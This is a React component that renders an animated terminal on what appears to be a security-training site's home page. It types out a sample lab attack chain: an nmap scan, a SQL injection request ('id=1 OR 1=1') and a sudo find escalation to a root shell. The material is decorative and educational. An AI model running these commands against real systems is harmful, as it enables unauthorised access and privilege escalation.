import { useEffect, useState } from 'react'

/* A looping, typed-out attack chain for the home page. Purely decorative:
   it mirrors the kinds of steps the labs teach, but uses no real lab answers. */
const SCRIPT = [
  { p: 'you@kali:~$ ', cmd: 'nmap -sV 10.10.5.20' },
  { out: 'PORT    STATE  SERVICE  VERSION\n22/tcp  open   ssh      OpenSSH 8.9\n80/tcp  open   http     nginx 1.24', cls: 'dim' },
  { p: 'you@kali:~$ ', cmd: "curl -s 'http://shop.lab/item?id=1 OR 1=1'" },
  { out: '{"items": [ ... 214 rows ... ]}   # all of them', cls: 'warn' },
  { p: 'you@kali:~$ ', cmd: 'ssh dev@10.10.5.20' },
  { p: 'dev@target:~$ ', cmd: 'sudo -l' },
  { out: '    (root) NOPASSWD: /usr/bin/find', cls: 'dim' },
  { p: 'dev@target:~$ ', cmd: 'sudo find . -exec /bin/sh \\; -quit' },
  { p: '# ', cmd: 'id', root: true },
  { out: 'uid=0(root) gid=0(root) groups=0(root)', cls: 'ok' },
]

const reduced = () => typeof window !== 'undefined' && window.matchMedia?.('(prefers-reduced-motion: reduce)').matches

export default function HeroTerminal() {
  const [done, setDone] = useState(() => (reduced() ? SCRIPT.length : 0))
  const [typed, setTyped] = useState('')

  useEffect(() => {
    if (reduced()) return
    let alive = true
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
    ;(async () => {
      while (alive) {
        for (let i = 0; i < SCRIPT.length && alive; i++) {
          const step = SCRIPT[i]
          if (step.cmd) {
            await sleep(450)
            for (let c = 1; c <= step.cmd.length && alive; c++) { setTyped(step.cmd.slice(0, c)); await sleep(28 + Math.random() * 40) }
            await sleep(260)
          } else await sleep(140)
          if (!alive) return
          setTyped(''); setDone(i + 1)
        }
        await sleep(4200)
        if (alive) { setDone(0); setTyped('') }
      }
    })()
    return () => { alive = false }
  }, [])

  const next = SCRIPT[done]
  return (
    <div className="hterm" aria-hidden="true">
      <div className="hterm-bar"><i /><i /><i /><span>engagement — 10.10.5.20</span></div>
      <div className="hterm-body">
        {SCRIPT.slice(0, done).map((s, i) => s.cmd
          ? <div key={i}><span className={s.root ? 'root' : 'pr'}>{s.p}</span>{s.cmd}</div>
          : <pre key={i} className={s.cls}>{s.out}</pre>)}
        {next?.cmd && <div><span className={next.root ? 'root' : 'pr'}>{next.p}</span>{typed}<b className="caret" /></div>}
        {!next && <div><span className="root"># </span><b className="caret" /></div>}
      </div>
    </div>
  )
}
